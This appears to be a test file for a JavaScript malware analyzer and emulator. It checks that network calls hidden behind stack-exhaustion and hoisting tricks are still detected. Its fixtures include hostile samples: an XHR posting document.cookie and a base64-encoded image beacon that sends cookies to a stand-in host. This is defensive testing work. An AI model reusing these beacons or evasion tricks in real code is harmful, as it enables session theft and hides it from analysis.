import test from 'node:test';
import assert from 'node:assert/strict';
import { analyzeSync as analyze } from '../src/index.js';
import { emulate, instrument, analyzeWithEmulation } from '../src/emulate.js';

const readable = (source) => analyze(source).deobfuscated.code;
const FETCH = 'fetch("https://c.example.net/x")';
// Recurses until the stack is gone and then acts once, swallowing whatever goes wrong.
const deep = (action) => `var done = 0; function f() { try { f(); } catch (e) { if (!done) { done = 1; try { ${action}; } catch (x) {} } } } f();`;
const OVERFLOW = 'function g() { g(); }';
const OUT_OF_STACK = /ran out of stack/;
const saysSo = (result, source) => {
  assert.equal(result.stopped, 'error', source);
  assert.ok(result.diagnostics.some((message) => OUT_OF_STACK.test(message)), source);
};

test('an action taken when the stack runs out is recorded, and the run is not called complete', async () => {
  for (const [kind, source] of [
    ['fetch', deep(FETCH)],
    ['websocket', deep('new WebSocket("wss://c.example.net/x")')],
    ['xhr', deep('var r = new XMLHttpRequest(); r.open("POST", "https://c.example.net/x"); r.send(document.cookie)')],
    ['image', deep('new Image().src = "https://c.example.net/x"')],
    ['fetch', `var done = 0; function f() { try { f(); } catch {} if (!done) { done = 1; try { ${FETCH}; } catch {} } } f();`],
    ['fetch', `var done = 0; function f() { try { f(); } catch ({ message }) { if (!done) { done = 1; try { ${FETCH}; } catch ({ name }) {} } } } f();`],
    ['fetch', `var done = 0; function f() { try { f(); } finally { if (!done) { done = 1; try { ${FETCH}; } finally { return; } } return; } } f();`],
    ['fetch', `eval(${JSON.stringify(deep(FETCH))})`],
    ['fetch', `new Function(${JSON.stringify(deep(FETCH))})()`],
  ]) {
    const result = await emulate(source);
    assert.ok(result.events.some((event) => event.kind === kind), `${kind} from ${source}`);
    saysSo(result, source);
  }
});

test('running out of stack is reported wherever the error is swallowed', async () => {
  for (const source of [
    'Promise.resolve().then(function () { g(); });',
    'new Promise(function () { g(); });',
    '(async function () { g(); })();',
    'eval(async () => 0); (async () => g())();',
    '(async (a = g()) => {})();',
    'setTimeout(g);',
    'fetch({ toString: g });',
    'Promise.resolve({ get then() { g(); } });',
    'Promise.resolve({ then() { g(); } });',
    'import({ toString: g });',
    'try { for (var x of { [Symbol.iterator]() { return { next() { return { done: false }; }, return() { g(); } }; } }) throw 1; } catch (e) {}',
    `with (document) { ${deep('location = "https://c.example.net/x"')} }`,
    'Object.getOwnPropertyNames(window).forEach(function (k) { try { window[k].full = 0; window[k].room = function () {}; } catch (e) {} }); try { g(); } catch (e) {}',
    'new Function("new.target; try { g(); } catch (e) {}")();',
    'new Function("a = function () { try { g(); } catch (e) {} }()", "")();',
    '(async function () {}).constructor("try { g(); } catch (e) {}")();',
  ]) saysSo(await emulate(`${OVERFLOW} ${source}`), source);
});

test('a verdict is not reassured by a run that ran out of stack', async () => {
  const report = await analyzeWithEmulation(deep(FETCH));
  assert.ok(report.indicators.urls.includes('https://c.example.net/x'));
  assert.ok(report.verdict.reasons.some((reason) => OUT_OF_STACK.test(reason)));
});

test('recursion that ends in time is not taken for a full stack', async () => {
  const result = await emulate(`function sum(n) { return n ? n + sum(n - 1) : 0; } fetch("https://c.example.net/?" + sum(400));
    try { throw new Error("stack overflow"); } catch (e) {}`);
  assert.equal(result.stopped, 'completed');
  assert.deepEqual(result.diagnostics, []);
  assert.deepEqual(result.events.map((event) => event.url), ['https://c.example.net/?80200']);
});

test('a call too large for what is left of the stack is reported at any depth', async () => {
  const locals = (count) => `var ${Array.from({ length: count }, (_, i) => `v${i}`)};`;
  for (const count of [0, 100, 1500, 3000, 8000]) {
    for (const depth of [400, 700, 721, 779, 790, 800, 805, 815, 830, 850]) {
      const source = `function act() { ${count ? locals(count) : ''} ${FETCH}; } function f(n) { if (n) return f(n - 1); try { act(); } catch (e) {} } f(${depth});`;
      const result = await emulate(source);
      assert.ok(result.events.length === 1, `${count} locals at ${depth}`);
    }
  }
});

test('recursion that only just fits is not taken for a full stack', async () => {
  const sum = (n) => emulate(`function sum(n) { return n ? n + sum(n - 1) : 0; } fetch("https://c.example.net/?" + sum(${n}));`);
  let fits = 0;
  for (let n = 760; n < 900; n += 10) {
    const result = await sum(n);
    if (result.stopped !== 'completed') { saysSo(result, `sum(${n})`); continue; }
    assert.deepEqual(result.diagnostics, []);
    assert.equal(result.events.length, 1);
    fits = n;
  }
  assert.ok(fits >= 840, `only ${fits} fit`);
});

test('the second run does not repeat an action whose numbers changed', async () => {
  const full = 'function g() { try { g(); } catch (e) {} } g();';
  for (const source of [
    'fetch("https://c.example.net/?" + Date.now() + Math.random());',
    'function k() { try { return k.toString().length; } catch (e) {} } fetch("https://c.example.net/" + k());',
  ]) assert.equal((await emulate(`${source} ${full}`)).events.length, 1, source);
  const hosts = await emulate(`fetch("https://192.0.2.1/x"); ${deep('fetch("https://192.0.2.2/x")')}`);
  assert.deepEqual(hosts.events.map((event) => event.url), ['https://192.0.2.1/x', 'https://192.0.2.2/x']);
});

test('a sample that keeps its stack runs exactly as written', async () => {
  const caught = 'function k() { try { return k.toString().length; } catch (e) { return 0; } }';
  assert.equal(instrument(caught), caught);
  const result = await emulate(`${caught}
    var url = "real" + k(), native = /native code/.test(Promise.prototype.then);
    (async () => { await Promise.resolve(); fetch("https://c.example.net/" + url + native); })();
    Promise.resolve().then(() => {}).then(() => { url = "decoy"; });
    try { throw { get message() { throw 0; } }; } catch (e) { fetch("https://c.example.net/caught"); }`);
  assert.equal(result.stopped, 'completed', JSON.stringify(result.diagnostics));
  assert.deepEqual(result.events.map((event) => event.url).sort(), ['https://c.example.net/caught', `https://c.example.net/real${caught.length}true`]);
});

test('the second run makes room in every catch and finally and still records eval', () => {
  const names = { direct: 'D', indirect: 'I', room: 'R' };
  assert.equal(instrument('try { a } catch { b } finally { c }', names), 'try { a } catch {R(); b } finally {R(); c }');
  assert.equal(instrument('try { a } catch ({ m = eval(x) }) {eval}', names), 'try { a } catch ({ m = eval(D(x)) }) {R();I}');
});

test('a value is not shown where it is read before the script assigns it', () => {
  for (const [source, early] of [
    ['log(x + "!"); var x = "a"; log(x + "?");', 'log(x + "!")'],
    ['if (x === undefined) { var x = "a"; log(x + "?"); }', 'if (x === undefined)'],
    ['(function () { log(x + "!"); })(); var x = "a"; log(x + "?");', 'log(x + "!")'],
    ['(function () { log(x + "!"); }).call(this); var x = "a"; log(x + "?");', 'log(x + "!")'],
    ['(function () { function f() { log(x + "!"); } f(); var x = "a"; log(x + "?"); })();', 'log(x + "!")'],
    ['(function () { var f = function () { log(x + "!"); }; f(); var x = "a"; log(x + "?"); })();', 'log(x + "!")'],
    ['(function () { function f() { g(); } function g() { log(x + "!"); } f(); var x = "a"; log(x + "?"); })();', 'log(x + "!")'],
    ['(function () { function f(n) { if (n) f(n - 1); log(x + "!"); } f(2); var x = "a"; log(x + "?"); })();', 'log(x + "!")'],
    ['log(x + "!"); (function () { x = "a"; log(x + "?"); })();', 'log(x + "!")'],
    ['(function () { log(x + "!"); x = "a"; log(x + "?"); })();', 'log(x + "!")'],
    ['on(function () { log(x + "!"); var x = "a"; log(x + "?"); });', 'log(x + "!")'],
    ['var y = x; var x = "a"; log(y + "!"); log(x + "?");', 'log(y + "!")'],
    ['for (var i = 0; i < 2; i++) log(x + "!"); var x = "a"; log(x + "?");', 'log(x + "!")'],
  ]) {
    const code = readable(source);
    assert.ok(code.includes(early), `${source} -> ${code}`);
    assert.ok(code.includes('log("a?")'), `${source} -> ${code}`);
  }
});

test('a value is still shown where the read may run after the assignment', () => {
  const inFunction = (source) => `(function () { ${source} })();`;
  for (const source of [
    'function f() { log(x + "!"); } var x = "a"; f();',
    inFunction('function f() { log(x + "!"); } f(); var x = "a"; f();'),
    inFunction('function g() { x = "a"; } function f() { g(); log(x + "!"); } f(); g();'),
    inFunction('function f() { log(x + "!"); } f(); var x = "a"; eval(more);'),
    // Anything on the page can call a global function: another script, a handler, a timer given text.
    'function f() { log(x + "!"); } f(); var x = "a"; window.f();',
    'function f() { log(x + "!"); } f(); var x = "a"; setTimeout("f()", 9);',
    'function g() { x = "a"; } window.g(); log(x + "!"); g();',
    'on(function () { log(x + "!"); }); var x = "a";',
    'function f() { log(x + "!"); } on(f); var x = "a";',
    'function f() { log(x + "!"); } var x = "a";',
    'for (var i = 0; i < 2; i++) { log(x + "!"); var x = "a"; }',
    'var s = [1, 0], i = 0; while (i < 2) { switch (s[i++]) { case 0: log(x + "!"); continue; case 1: var x = "a"; continue; } }',
    'while (go()) { (function () { log(x + "!"); })(); var x = "a"; }',
    '(function t() { log(x + "!"); setTimeout(t); })(); var x = "a";',
    '(function () { log(x + "!"); setTimeout(arguments.callee); })(); var x = "a";',
    '(function () { log(x + "!"); setTimeout(() => arguments["callee"]()); })(); var x = "a";',
    '(function () { log(x + "!"); var { callee } = arguments; setTimeout(callee); })(); var x = "a";',
    '(async function () { await 0; log(x + "!"); })(); var x = "a";',
    'setInterval(function () { log(x + "!"); x = "a"; });',
    inFunction('function f() { log(x + "!"); x = "a"; } f(); f();'),
    '(function () { log(x + "!"); })(x = "a");',
    'function g() { x = "a"; } g(); log(x + "!");',
    'switch (0) { default: log(x + "!"); break; case (x = "a"): }',
    'var { y = log(x + "!") } = (x = "a", {});',
    '[y = log(x + "!")] = [void (x = "a")];',
    'class A { b = log(x + "!"); } var x = "a"; new A();',
  ]) assert.ok(readable(source).includes('log("a!")'), `${source} -> ${readable(source)}`);
});

test('a finding is not lost when the value may be there in time', () => {
  const payload = Buffer.from('new Image().src = "https://c.example.net/p?" + document.cookie').toString('base64');
  for (const source of [
    `(function () { function init() { p = "${payload}"; } function run() { init(); eval(atob(p)); } run(); init(); })();`,
    `function run() { eval(atob(p)); } run(); var p = "${payload}"; setTimeout("run()", 500);`,
  ]) assert.ok(analyze(source).findings.some((finding) => finding.id === 'data-exfiltration'), source);
});

test('code that can run again reads what its last run left', () => {
  const payload = Buffer.from('new Image().src = "https://c.example.net/p?" + document.cookie').toString('base64');
  const again = `try { eval(atob(p)) } catch (e) {} p = '${payload}'`;
  for (const source of [
    `<button onclick="${again}">b</button>`,
    `setInterval("${again}", 100);`,
    `var h = new Function("${again}"); h(); h();`,
    `(function () { function g() { setTimeout(g.caller); } function f() { ${again}; g(); } f(); })();`,
  ]) assert.ok(analyze(source).findings.some((finding) => finding.id === 'data-exfiltration'), source);
});
